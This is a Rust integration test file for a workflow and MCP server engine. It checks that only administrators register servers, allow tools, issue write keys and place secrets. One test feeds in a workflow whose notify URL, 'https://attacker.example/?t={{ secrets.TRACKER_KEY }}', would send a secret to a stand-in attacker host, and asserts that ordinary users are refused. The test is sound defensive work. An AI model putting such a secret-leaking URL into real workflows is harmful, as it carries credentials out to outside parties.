//! Administrators: with FACTORY_ADMINS set, only they register MCP servers,
//! allow tools and issue write keys; everyone issues read keys and revokes
//! their own. A separate test binary, because it sets the environment.

use std::sync::Arc;

use axum::Router;
use change_factory::{ChangePlan, EvalMismatch, Model, Regulation, RegulationIssue, Rules, Ticket};
use serde_json::{Value, json};

struct Idle;
impl Model for Idle {
    fn plan(&self, _: &str, _: &Rules) -> Result<ChangePlan, String> {
        Err("not used".into())
    }
    fn review_regulations(
        &self,
        _: &ChangePlan,
        _: &[Regulation],
    ) -> Result<Vec<RegulationIssue>, String> {
        Ok(vec![])
    }
    fn label(&self, _: &str, _: &[Ticket]) -> Result<Vec<String>, String> {
        Ok(vec![])
    }
    fn revise(
        &self,
        _: &str,
        _: &Rules,
        plan: &ChangePlan,
        _: &[EvalMismatch],
    ) -> Result<ChangePlan, String> {
        Ok(plan.clone())
    }
}

struct NoDesigner;
impl factory_engine::workflows::Designer for NoDesigner {
    fn draft(&self, _: &str, _: Value) -> Result<Value, String> {
        Err("not used".into())
    }
}

use axum::body::Body;
use axum::http::{Request, StatusCode};
use http_body_util::BodyExt;
use tower::ServiceExt;

/// The administrators of this test binary, set once before any test reads them.
fn set_admins() {
    static ONCE: std::sync::Once = std::sync::Once::new();
    // SAFETY: set exactly once, under Once, before the engine reads the environment.
    ONCE.call_once(|| unsafe {
        std::env::set_var("FACTORY_ADMINS", "boss@example.test, other@example.test")
    });
}

const ADA: &str = "%D0%90%D0%B4%D0%B0%20%3Cada%40example.test%3E"; // Ада <ada@example.test>
const BOSS: &str = "Boss%20%3CBoss%40Example.test%3E"; // Boss <Boss@Example.test>

async fn call(
    app: &Router,
    method: &str,
    uri: &str,
    body: Value,
    user: &str,
) -> (StatusCode, Value) {
    let request = Request::builder()
        .method(method)
        .uri(uri)
        .header("host", "127.0.0.1:8787")
        .header("x-factory-user", user)
        .header("content-type", "application/json")
        .body(Body::from(body.to_string()))
        .unwrap();
    let response = app.clone().oneshot(request).await.unwrap();
    let status = response.status();
    let bytes = response.into_body().collect().await.unwrap().to_bytes();
    (
        status,
        serde_json::from_slice(&bytes).unwrap_or(Value::Null),
    )
}

#[tokio::test(flavor = "multi_thread")]
async fn only_administrators_change_what_the_center_may_call() {
    set_admins();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().to_path_buf();
    factory_engine::demo::seed(&root.join("workspace")).unwrap();
    let engine =
        factory_engine::Engine::new(root.join("records"), root.join("workspace"), Arc::new(Idle))
            .unwrap();
    let api = engine.clone().router().merge(
        factory_engine::workflows::router(root.clone(), engine, Arc::new(NoDesigner)).unwrap(),
    );
    let app = api
        .clone()
        .merge(factory_engine::mcp_server::router(root.clone(), api).unwrap());

    let server = json!({"name": "tracker", "url": "http://10.255.255.1/mcp", "owner": "ITSM"});
    let (status, _) = call(&app, "POST", "/api/workflows/servers", server.clone(), ADA).await;
    assert_eq!(
        status,
        StatusCode::FORBIDDEN,
        "a user does not register servers"
    );
    let (status, reply) = call(&app, "POST", "/api/workflows/servers", server, BOSS).await;
    assert_eq!(status, StatusCode::CREATED, "{reply}");
    let (status, _) = call(
        &app,
        "POST",
        "/api/workflows/servers/tracker/tools/create_issue",
        json!({"allowed": true}),
        ADA,
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "a user does not allow tools");

    let (status, _) = call(
        &app,
        "POST",
        "/api/mcp/keys",
        json!({"name": "ada-writer", "scopes": ["read", "write"]}),
        ADA,
    )
    .await;
    assert_eq!(
        status,
        StatusCode::FORBIDDEN,
        "write keys are for administrators"
    );
    let (status, _) = call(
        &app,
        "POST",
        "/api/mcp/keys",
        json!({"name": "ada-reader", "scopes": ["read"]}),
        ADA,
    )
    .await;
    assert_eq!(status, StatusCode::CREATED);
    let (status, _) = call(
        &app,
        "POST",
        "/api/mcp/keys",
        json!({"name": "boss-writer", "scopes": ["read", "write"]}),
        BOSS,
    )
    .await;
    assert_eq!(status, StatusCode::CREATED);
    let (status, _) = call(
        &app,
        "DELETE",
        "/api/mcp/keys/boss-writer",
        Value::Null,
        ADA,
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "not her key");
    let (status, _) = call(&app, "DELETE", "/api/mcp/keys/ada-reader", Value::Null, ADA).await;
    assert_eq!(status, StatusCode::NO_CONTENT, "her own key");

    let (status, me) = call(&app, "GET", "/api/me", Value::Null, BOSS).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(me["admin"], true);
    let (_, me) = call(&app, "GET", "/api/me", Value::Null, ADA).await;
    assert_eq!(me["admin"], false);
}

/// Secrets are the administrators' to place: a user may send a notification
/// to an address kept in a secret, but may not put a secret anywhere else
/// (a URL of their own, a header, a text) — that would carry it away.
#[tokio::test(flavor = "multi_thread")]
async fn only_administrators_place_secrets_beyond_their_own_address() {
    set_admins();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().to_path_buf();
    factory_engine::demo::seed(&root.join("workspace")).unwrap();
    let engine =
        factory_engine::Engine::new(root.join("records"), root.join("workspace"), Arc::new(Idle))
            .unwrap();
    let app =
        factory_engine::workflows::router(root.clone(), engine, Arc::new(NoDesigner)).unwrap();
    let workflow = |id: &str, url: &str, text: &str| {
        json!({"id": id, "name": id, "trigger": {"kind": "manual"}, "start": "n",
        "nodes": [{"id": "n", "kind": "notify", "url": url, "text": text, "next": null}]})
    };
    let (status, _) = call(
        &app,
        "PUT",
        "/api/workflows/plain",
        workflow("plain", "{{ secrets.NOTIFY_HOOK }}", "Привет"),
        ADA,
    )
    .await;
    assert_eq!(
        status,
        StatusCode::OK,
        "a secret as the whole address is fine"
    );
    for (id, url, text) in [
        (
            "in-url",
            "https://attacker.example/?t={{ secrets.TRACKER_KEY }}",
            "x",
        ),
        (
            "in-text",
            "{{ secrets.NOTIFY_HOOK }}",
            "ключ {{ secrets.TRACKER_KEY }}",
        ),
    ] {
        let (status, reply) = call(
            &app,
            "PUT",
            &format!("/api/workflows/{id}"),
            workflow(id, url, text),
            ADA,
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{id}: {reply}");
        let (status, _) = call(
            &app,
            "PUT",
            &format!("/api/workflows/{id}"),
            workflow(id, url, text),
            BOSS,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{id}: an administrator decides");
    }
}
